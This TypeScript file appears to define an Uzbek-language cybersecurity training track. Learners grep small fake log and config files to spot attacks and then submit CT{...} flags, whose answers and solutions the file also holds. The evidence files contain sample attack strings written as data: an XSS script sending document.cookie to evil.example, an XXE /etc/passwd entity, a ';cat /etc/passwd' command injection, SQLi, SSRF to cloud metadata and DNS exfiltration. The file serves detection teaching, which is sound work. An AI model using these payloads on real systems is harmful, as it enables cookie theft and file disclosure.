// «Cyber Core» yönalişi: topics.ts dagi har bir mavzuga docs + terminalda bitta vazifa (dalil fayli ustida).
// Qatorlar tartibi topicGroups dagi mavzular tartibi bilan bir xil. Hozirça faqat özbekça.
import type { Tree } from '../terminal/fs';
import type { Challenge, Group, Lesson, Plan, Text } from './recruit';
import { topicGroups } from './topics';

/** [id, menyudagi nom, fayl, fayl mazmuni, buyruq, javobda bölişi şart matn, vazifa] */
type Row = [string, string, string, string, string, string, string];
/** [savol, javob, maslahat, yeçim buyrugi] */
type Flag = [string, string, string, string];

const sections: Record<string, { group: Group; rows: Row[]; flag: Flag }> = {
  web: {
    group: 'cWeb',
    rows: [
      ['sqli', 'sqli', 'access.log', "GET /login?user=ali 200\nGET /login?user=admin'-- 200\nGET /home 200\n", "grep -- \"'--\" web/access.log", "admin'--", 'Logdan SQL injection urinişini toping (-- belgisi böyiça).'],
      ['xss', 'xss', 'comments.txt', 'Zör maqola!\n<script>fetch("//evil.example?c="+document.cookie)</script>\nRahmat\n', 'grep script web/comments.txt', 'evil.example', 'Izohlar içidan skript yaşirilganini toping.'],
      ['csrf', 'csrf', 'cookies.txt', 'Set-Cookie: session=abc; HttpOnly; SameSite=None\nSet-Cookie: theme=dark; SameSite=Lax\n', 'grep SameSite=None web/cookies.txt', 'session=abc', 'CSRF ga oçiq (SameSite=None) cookie ni toping.'],
      ['idor', 'idor', 'orders.log', 'user=ali GET /order/15 200\nuser=ali GET /order/16 200 owner=vali\nuser=vali GET /order/16 200\n', 'grep owner= web/orders.log', 'owner=vali', 'Birovning buyurtmasi oçilgan qatorni toping.'],
      ['xxe', 'xxe', 'upload.xml', '<?xml version="1.0"?>\n<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n<order>&x;</order>\n', 'grep ENTITY web/upload.xml', 'file:///etc/passwd', 'Yuklangan XML da taşqi entity ni toping.'],
      ['cmdi', 'cmd-injection', 'ping.log', 'ping host=10.0.0.1\nping host=8.8.8.8;cat /etc/passwd\n', "grep ';' web/ping.log", 'cat /etc/passwd', 'Qöşimça buyruq ulangan sörovni toping.'],
      ['ssrf', 'ssrf', 'preview.log', 'preview url=https://news.example/a\npreview url=http://169.254.169.254/latest/meta-data/\n', 'grep 169.254 web/preview.log', 'meta-data', 'Içki metadata manziliga qilingan sörovni toping.'],
    ],
    flag: ['access.log da hujumçi qaysi foydalanuvçi nomidan kirmoqçi? submit CT{nom}', 'admin', "' belgisi bor qatorga qarang", 'cat web/access.log'],
  },
  network: {
    group: 'cNetwork',
    rows: [
      ['handshake', 'handshake', 'tcp.txt', '1 client > server [SYN]\n2 server > client [SYN, ACK]\n3 client > server [ACK]\n', 'cat network/tcp.txt', 'SYN, ACK', 'TCP ulaniş qadamlarini köring.'],
      ['firewall', 'firewall', 'rules.txt', 'default deny incoming\nallow 22/tcp from 10.0.0.0/24\nallow 443/tcp\nallow 3306/tcp from any\n', 'grep any network/rules.txt', '3306', 'Hammaga oçiq qolgan xavfli qoidani toping.'],
      ['idsips', 'ids/ips', 'sensor.log', 'IDS alert: port scan from 198.51.100.7\nIPS drop: exploit from 198.51.100.9\n', 'grep drop network/sensor.log', '198.51.100.9', 'IPS qaysi manzilni bloklaganini toping.'],
      ['vpn', 'vpn', 'wg0.conf', '[Interface]\nAddress = 10.8.0.2/24\n[Peer]\nEndpoint = vpn.acme.example:51820\nAllowedIPs = 0.0.0.0/0\n', 'grep Endpoint network/wg0.conf', 'vpn.acme.example', 'VPN qaysi serverga ulanişini toping.'],
      ['dmz', 'dmz', 'zones.txt', 'zone=dmz web 203.0.113.10\nzone=dmz mail 203.0.113.11\nzone=lan db 10.0.0.5\n', 'grep dmz network/zones.txt', 'mail', 'DMZ da turgan serverlarni körsating.'],
      ['nat', 'nat', 'nat.txt', '192.168.1.10:51000 -> 203.0.113.5:40001\n192.168.1.11:51001 -> 203.0.113.5:40002\n', 'cat network/nat.txt', '203.0.113.5', 'NAT jadvalida taşqi IP ni köring.'],
      ['ports', 'ports', 'scan.txt', '22/tcp open ssh\n23/tcp open telnet\n443/tcp open https\n', 'grep telnet network/scan.txt', '23/tcp', 'Şifrsiz xizmat portini toping.'],
      ['dns', 'dns', 'dns.log', 'query www.acme.example A\nquery aGVsbG8gd29ybGQgc2VjcmV0.t.evil.example TXT\n', 'grep TXT network/dns.log', 'evil.example', 'DNS tunneling ga oxşaş şubhali sörovni toping.'],
      ['arp', 'arp', 'arp.txt', '192.168.1.1 aa:bb:cc:00:00:01\n192.168.1.20 de:ad:be:ef:00:66\n192.168.1.1 de:ad:be:ef:00:66\n', 'grep de:ad network/arp.txt', '192.168.1.1', 'Şlyuz nomidan gapirayotgan begona MAC ni toping.'],
    ],
    flag: ['ARP jadvalida hujumçining asl IP manzili qaysi? submit CT{ip}', '192.168.1.20', 'Bir xil MAC ikki IP da turibdi', 'cat network/arp.txt'],
  },
  crypto: {
    group: 'cCrypto',
    rows: [
      ['hash', 'hash', 'note.txt', 'Toshkent\n', 'sha256sum crypto/note.txt', 'note.txt', 'note.txt faylining SHA-256 hashini hisoblang.'],
      ['aesrsa', 'aes/rsa', 'algos.txt', 'AES-256 symmetric one-key\nRSA-2048 asymmetric public+private\n', 'grep asymmetric crypto/algos.txt', 'RSA', 'Ikki kalitli algoritmni toping.'],
      ['tls', 'tls', 'tls.txt', 'subject: shop.local\nissuer: Test CA\nprotocol: TLSv1.3\nexpires: 2027-05-01\n', 'grep protocol crypto/tls.txt', 'TLSv1.3', 'Ulaniş qaysi TLS talqinida ekanini toping.'],
      ['salt', 'salt', 'shadow.txt', 'ali:$2b$12$Qx9saltAAAA:hash1\nvali:md5:5f4dcc3b5aa765d61d8327deb882cf99\n', 'grep md5 crypto/shadow.txt', 'vali', 'Parol salt siz, eski usulda saqlangan foydalanuvçini toping.'],
    ],
    flag: ['Qaysi foydalanuvçining paroli zaif usulda saqlangan? submit CT{nom}', 'vali', 'shadow.txt ga qarang', 'cat crypto/shadow.txt'],
  },
  malware: {
    group: 'cMalware',
    rows: [
      ['types', 'turlari', 'report.txt', 'sample1: öz-özidan tarmoqda tarqaldi\nsample2: fayllarni şifrlab pul söradi\nsample3: öyin qiyofasida keldi\n', 'grep pul malware/report.txt', 'sample2', 'Ransomware belgisi bor namunani toping.'],
      ['detect', 'aniqlaş', 'strings.txt', 'kernel32.dll\nhttp://c2.evil.example/beacon\nHello\n', 'grep http malware/strings.txt', 'c2.evil.example', 'Statik tahlil: fayl içidagi boşqaruv serveri manzilini toping.'],
      ['defence', 'himoya', 'backup.txt', 'daily: same disk\nweekly: offline, tested\n', 'grep offline malware/backup.txt', 'weekly', 'Ransomware dan qutqaradigan backup qaysi ekanini toping.'],
    ],
    flag: ['Tarmoqda özi tarqalgan namuna qaysi? submit CT{sampleN}', 'sample1', 'Worm belgisini qidiring', 'cat malware/report.txt'],
  },
  ir: {
    group: 'cIr',
    rows: [
      ['process', 'jarayon', 'playbook.txt', '1 tayyorgarlik\n2 aniqlaş\n3 containment: hostni tarmoqdan ajratiş\n4 tozalaş\n5 tiklaş\n6 xulosa\n', 'grep containment ir/playbook.txt', 'tarmoqdan', 'Cheklaş bosqiçida nima qilinişini toping.'],
      ['forensic', 'forensika', 'volatile.txt', 'ps: /tmp/.x --connect 198.51.100.66\nnet: ESTABLISHED 198.51.100.66:4444\n', 'grep ESTABLISHED ir/volatile.txt', '4444', 'Xotiradan olingan faol ulanişni toping.'],
      ['logs', 'loglar', 'auth.log', 'Failed password for root from 198.51.100.66\nFailed password for root from 198.51.100.66\nAccepted password for root from 198.51.100.66\n', 'grep Accepted ir/auth.log', 'root', 'Hujumçi muvaffaqiyatli kirgan qatorni toping.'],
    ],
    flag: ['Hujumçining IP manzili? submit CT{ip}', '198.51.100.66', 'auth.log', 'cat ir/auth.log'],
  },
  siem: {
    group: 'cSiem',
    rows: [
      ['siemx', 'siem', 'alerts.txt', 'level=3 login ok\nlevel=12 web shell created\nlevel=5 failed login\n', 'grep level=12 siem/alerts.txt', 'web shell', 'Eng muhim ogohlantirişni toping.'],
      ['socrole', 'soc', 'queue.txt', 'T1 scanner-test false-positive\nT2 brute-force escalate-L2\n', 'grep escalate siem/queue.txt', 'T2', 'L2 ga uzatilgan çiptani toping.'],
      ['sigma', 'sigma', 'rule.yml', 'title: Failed logons\nlogsource: windows/security\ndetection:\n  EventID: 4625\nlevel: medium\n', 'grep EventID siem/rule.yml', '4625', 'Qoida qaysi hodisani qidirayotganini toping.'],
      ['events', 'event-id', 'security.log', '4625 failed logon user=admin\n4625 failed logon user=admin\n4624 successful logon user=admin type=10\n4720 account created user=support$\n1102 audit log cleared\n', 'grep 4624 siem/security.log', 'type=10', 'Muvaffaqiyatli kiriş hodisasini toping.'],
    ],
    flag: ['Hujumçi yaratgan yangi akkaunt nomi? submit CT{nom}', 'support$', '4720 hodisasi', 'grep 4720 siem/security.log'],
  },
  iam: {
    group: 'cIam',
    rows: [
      ['factors', 'mfa', 'users.txt', 'ali: password+totp\nvali: password+pin\nguli: password+securitykey\n', 'grep pin iam/users.txt', 'vali', 'Aslida MFA emas akkauntni toping.'],
      ['rbac', 'rbac', 'roles.txt', 'developer: read,write\nintern: read,write,delete,admin\n', 'grep admin iam/roles.txt', 'intern', 'Least privilege buzilgan rolni toping.'],
      ['oauth', 'oauth', 'token.txt', 'scope=openid profile contacts.write\naud=photo-printer\nexp=3600\n', 'grep scope iam/token.txt', 'contacts.write', 'Ilova söragan ruxsatlarni tekşiring.'],
      ['kerberos', 'kerberos', 'kdc.log', 'AS-REQ user=ali TGT issued\nTGS-REQ user=ali service=MSSQL enc=RC4\n', 'grep RC4 iam/kdc.log', 'MSSQL', 'Kuçsiz şifrli xizmat çiptasini toping.'],
    ],
    flag: ['Ortiqça huquqli rol nomi? submit CT{rol}', 'intern', 'roles.txt', 'cat iam/roles.txt'],
  },
  cloud: {
    group: 'cCloud',
    rows: [
      ['shared', 'shared', 'duty.txt', 'physical-servers: provider\nuser-passwords: customer\nbucket-settings: customer\n', 'grep customer cloud/duty.txt', 'bucket-settings', 'Sizning zimmangizdagi işlarni körsating.'],
      ['s3', 's3', 'buckets.txt', 'acme-logs public=false\nacme-backup public=true\n', 'grep public=true cloud/buckets.txt', 'acme-backup', 'Hammaga oçiq bucket ni toping.'],
      ['iamerr', 'iam', 'policy.json', '{\n  "Effect": "Allow",\n  "Action": "*",\n  "Resource": "*"\n}\n', 'grep Action cloud/policy.json', '*', 'Siyosatdagi haddan taşqari keng ruxsatni toping.'],
      ['cspm', 'cspm', 'posture.txt', 'PASS encryption\nFAIL port 3389 open to 0.0.0.0/0\n', 'grep FAIL cloud/posture.txt', '3389', 'CSPM hisobotidagi xatoni toping.'],
      ['ciem', 'ciem', 'entitlements.txt', 'ci-bot: 212 permissions, used 4\nali: 12 permissions, used 11\n', 'grep ci-bot cloud/entitlements.txt', 'used 4', 'Ortiqça huquqli akkauntni toping.'],
    ],
    flag: ['Oçiq qolgan bucket nomi? submit CT{nom}', 'acme-backup', 'buckets.txt', 'cat cloud/buckets.txt'],
  },
  passwords: {
    group: 'cPass',
    rows: [
      ['policy', 'siyosat', 'policy.txt', 'min-length: 6\nforce-change-days: 30\nbreached-check: off\n', 'grep breached passwords/policy.txt', 'off', 'Sizib çiqqan parollar tekşiruvi yoqilganmi, körib çiqing.'],
      ['manager', 'menejer', 'vault.txt', 'mail: unique\nshop: REUSED\nbank: unique\n', 'grep REUSED passwords/vault.txt', 'shop', 'Parol takrorlangan saytni toping.'],
      ['stuffing', 'stuffing', 'login.log', 'ip=203.0.113.9 user=ali pass=leaked-pair ok\nip=203.0.113.9 user=vali pass=leaked-pair fail\n', 'grep ok passwords/login.log', 'ali', 'Sizgan juftlik qaysi akkauntni oçganini toping.'],
      ['spraying', 'spraying', 'spray.log', 'Winter2026! -> ali fail\nWinter2026! -> vali fail\nWinter2026! -> guli ok\n', 'grep ok passwords/spray.log', 'guli', 'Spraying natijasida oçilgan akkauntni toping.'],
    ],
    flag: ['Spraying da qaysi parol işlatilgan? submit CT{parol}', 'Winter2026!', 'spray.log', 'cat passwords/spray.log'],
  },
  social: {
    group: 'cSocial',
    rows: [
      ['phishing', 'phishing', 'mail.txt', 'From: support@paypa1.example\nSubject: Hisobingiz 1 soatda yopiladi!\n', 'grep From social/mail.txt', 'paypa1', 'Xat yuboruvçisidagi aldovni toping.'],
      ['pretext', 'pretext', 'call.txt', '- Men IT bölimidanman.\n- Telefoningizga kelgan kodni ayting.\n', 'grep kod social/call.txt', 'kodni', 'Qöngiroqdagi xavfli talabni toping.'],
      ['training', 'öqitiş', 'drill.txt', 'sent=50\nclicked=12\nreported=3\n', 'grep reported social/drill.txt', '3', 'Sinov fişingida neça kişi xabar berganini toping.'],
    ],
    flag: ['Soxta domen nomi? submit CT{domen}', 'paypa1.example', 'mail.txt dagi @ dan keyingi qism', 'cat social/mail.txt'],
  },
  frameworks: {
    group: 'cFrame',
    rows: [
      ['nist', 'nist-csf', 'csf.txt', 'Govern\nIdentify\nProtect\nDetect\nRespond\nRecover\n', 'cat frameworks/csf.txt', 'Govern', 'NIST CSF funksiyalarini köring.'],
      ['iso', 'iso27001', 'annex.txt', 'organizational 37\npeople 8\nphysical 14\ntechnological 34\n', 'grep people frameworks/annex.txt', '8', 'Odamlarga oid nazoratlar sonini toping.'],
      ['owasp10', 'owasp', 'findings.txt', 'A01 Broken Access Control: 4\nInjection: 1\n', 'grep A01 frameworks/findings.txt', 'Access Control', 'Auditda A01 toifasidagi topilmani körsating.'],
      ['cis', 'cis', 'cis.txt', 'CIS1 inventory: missing\nCIS6 access control: ok\n', 'grep missing frameworks/cis.txt', 'inventory', 'Bajarilmagan nazoratni toping.'],
      ['attack', 'att&ck', 'mapping.txt', 'T1053 Scheduled Task tactic=Persistence\nT1110 Brute Force tactic=Credential-Access\n', 'grep T1053 frameworks/mapping.txt', 'Persistence', 'T1053 texnikasining maqsadini toping.'],
    ],
    flag: ['ISO faylidagi 4 guruh nazoratlari jami neçta? submit CT{son}', '93', 'Sonlarni qöşing', 'cat frameworks/annex.txt'],
  },
  vulns: {
    group: 'cVulns',
    rows: [
      ['cvss', 'cvss', 'scan.txt', 'CVE-2021-44228 cvss=10.0 internet-facing\nCVE-2099-0001 cvss=3.1 internal\n', 'grep cvss=10.0 vulns/scan.txt', 'CVE-2021-44228', 'Kritik zaiflikni toping.'],
      ['patch', 'patch', 'patches.txt', 'web01 log4j 2.14 PENDING\ndb01 postgres DONE\n', 'grep PENDING vulns/patches.txt', 'web01', 'Hali yamalmagan serverni toping.'],
      ['risk', 'risk', 'risk.txt', 'web01 likelihood=5 impact=5\nkiosk likelihood=2 impact=1\n', 'grep impact=5 vulns/risk.txt', 'web01', 'Riski eng yuqori aktivni toping.'],
    ],
    flag: ['Log4Shell ning CVE raqami? submit CT{CVE-...}', 'CVE-2021-44228', 'scan.txt', 'cat vulns/scan.txt'],
  },
  pentest: {
    group: 'cPentest',
    rows: [
      ['scope', 'scope', 'scope.txt', 'allowed: 10.10.10.0/24\nforbidden: payments.acme.example\n', 'grep forbidden pentest/scope.txt', 'payments', 'Avval tegiş mumkin bölmagan nişonni aniqlang.'],
      ['vapt', 'va/pt', 'types.txt', 'report-A: 40 ta zaiflik röyxati, ekspluatatsiya yöq\nreport-B: admin huquqi olindi\n', 'grep admin pentest/types.txt', 'report-B', 'Qaysi hisobot pentest ekanini toping.'],
      ['phases', 'bosqiçlar', 'phases.txt', '1 scope\n2 recon\n3 enumeration\n4 exploitation\n5 post-exploitation\n6 report\n', 'grep 2 pentest/phases.txt', 'recon', 'Ruxsatdan keyingi birinçi bosqiçni toping.'],
      ['payload', 'exploit', 'module.txt', 'exploit: log4shell\npayload: reverse-shell\npoc: dns-callback\n', 'grep payload pentest/module.txt', 'reverse-shell', 'Kirgandan keyin bajariladigan qismni toping.'],
      ['tools', 'vositalar', 'tools.txt', 'nmap: ports\nburp: web requests\nwireshark: packets\n', 'grep packets pentest/tools.txt', 'wireshark', 'Paket tahlili vositasini toping.'],
    ],
    flag: ['Zarar yetkazmay isbotlagan PoC usuli? submit CT{usul}', 'dns-callback', 'module.txt', 'cat pentest/module.txt'],
  },
  coding: {
    group: 'cCoding',
    rows: [
      ['input', 'input', 'app.js', 'const id = req.query.id;\ndb.query("SELECT * FROM t WHERE id=" + id);\n', 'grep SELECT coding/app.js', '+ id', 'Tekşirilmagan kiritiş işlatilgan qatorni toping.'],
      ['output', 'output', 'view.js', 'title.textContent = name;\nbox.innerHTML = comment;\n', 'grep innerHTML coding/view.js', 'comment', 'Kodlanmagan çiqişni toping.'],
      ['overflow', 'overflow', 'main.c', 'char buf[8];\ngets(buf);\n', 'grep gets coding/main.c', 'gets(buf)', 'Buffer overflow beradigan funksiyani toping.'],
      ['secrets', 'secrets', 'config.py', 'DEBUG = False\nAPI_KEY = "test-key-not-real"\n', 'grep KEY coding/config.py', 'API_KEY', 'Kodga yozib qöyilgan kalitni toping.'],
    ],
    flag: ['C kodidagi xavfli funksiya nomi? submit CT{nom}', 'gets', 'main.c', 'cat coding/main.c'],
  },
  endpoint: {
    group: 'cEndpoint',
    rows: [
      ['edr', 'edr', 'edr.log', 'winword.exe -> powershell.exe -enc SQBFAFgA\nexplorer.exe -> chrome.exe\n', 'grep powershell endpoint/edr.log', 'winword', 'Şubhali jarayon zanjirini toping.'],
      ['harden', 'hardening', 'sshd_config', 'PermitRootLogin yes\nPasswordAuthentication no\n', 'grep PermitRootLogin endpoint/sshd_config', 'yes', 'Mustahkamlanmagan sozlamani toping.'],
      ['allowlist', 'allowlist', 'applocker.log', 'ALLOWED excel.exe\nBLOCKED miner.exe\n', 'grep BLOCKED endpoint/applocker.log', 'miner', 'Bloklangan dasturni toping.'],
    ],
    flag: ['PowerShell ni işga tuşirgan dastur? submit CT{nom.exe}', 'winword.exe', 'edr.log', 'cat endpoint/edr.log'],
  },
  wireless: {
    group: 'cWifi',
    rows: [
      ['wpa', 'wpa3', 'router.txt', 'security: WPA2\nwps: enabled\n', 'grep wps wireless/router.txt', 'enabled', 'Routerdagi xavfli sozlamani toping.'],
      ['eviltwin', 'evil-twin', 'aps.txt', 'CafeNet 00:11:22:33:44:55 WPA2\nCafeNet 66:77:88:99:aa:bb OPEN\n', 'grep OPEN wireless/aps.txt', '66:77', 'Soxta egizak nuqtani toping.'],
      ['rogue', 'rogue-ap', 'wids.log', 'authorized AP-1\nUNAUTHORIZED TP-Link port=Gi0/7\n', 'grep UNAUTHORIZED wireless/wids.log', 'Gi0/7', 'Ruxsatsiz nuqta qaysi portga ulanganini toping.'],
    ],
    flag: ['Soxta CafeNet ning şifrlaş turi? submit CT{tur}', 'OPEN', 'aps.txt', 'cat wireless/aps.txt'],
  },
  privacy: {
    group: 'cPrivacy',
    rows: [
      ['gdpr', 'gdpr', 'breach.txt', 'detected: Monday 09:00\nauthority-deadline-hours: 72\n', 'grep deadline privacy/breach.txt', '72', 'Nazorat organiga xabar beriş muddatini toping.'],
      ['pii', 'pii', 'export.csv', 'product,price\nphone,100\nemail,ali@acme.example\n', 'grep @ privacy/export.csv', 'ali@', 'Faylga aralaşib qolgan şaxsiy ma\'lumotni toping.'],
      ['classify', 'tasnif', 'labels.txt', 'press-release: public\nsalary-list: confidential\n', 'grep confidential privacy/labels.txt', 'salary', 'Maxfiy deb belgilangan hujjatni toping.'],
    ],
    flag: ['Maxfiy hujjat nomi? submit CT{nom}', 'salary-list', 'labels.txt', 'cat privacy/labels.txt'],
  },
};

const same = (value: string): Text => ({ uz: value, en: value, ru: value });
const files: Tree = Object.fromEntries(Object.entries(sections).map(([dir, s]) => [dir, Object.fromEntries(s.rows.map((r) => [r[2], r[3]]))]));
/** «grep x fayl» → grep; javobda marker bolişi şart */
const word = (line: string) => line.trim().split(' ')[0];

const lessons: Lesson[] = [];
const challenges: Challenge[] = [];
const plan: Plan = {};
const solved: Record<string, string[]> = {};

for (const group of topicGroups) {
  const section = sections[group.id];
  section.rows.forEach(([id, command, file, , syntax, marker, task], i) => {
    const topic = group.topics[i];
    solved[id] = [syntax];
    lessons.push({
      id, group: section.group, command, full: topic.title, syntax, what: same(topic.text), when: same(`Dalil fayli: ${group.id}/${file}`), task: same(task), setup: files,
      check: (_s, line, r) => r.ok && word(line) === word(syntax) && line.includes(file) && r.output.includes(marker),
    });
  });
  const [question, answer, hint, solution] = section.flag;
  const id = `${group.id}-flag`;
  solved[id] = [solution, `submit CT{${answer}}`];
  plan[section.group] = [id];
  challenges.push({
    id, difficulty: 1, points: 100, title: same(`${group.title}: flag`), story: same(`${group.title} bölimi yakuni.`), task: same(question), hints: [same(hint)], setup: files,
    check: (_s, line) => line === `submit CT{${answer}}`,
  });
}

export const coreTrack = { lessons, challenges, plan, playground: files };
export const coreSolutions = solved;
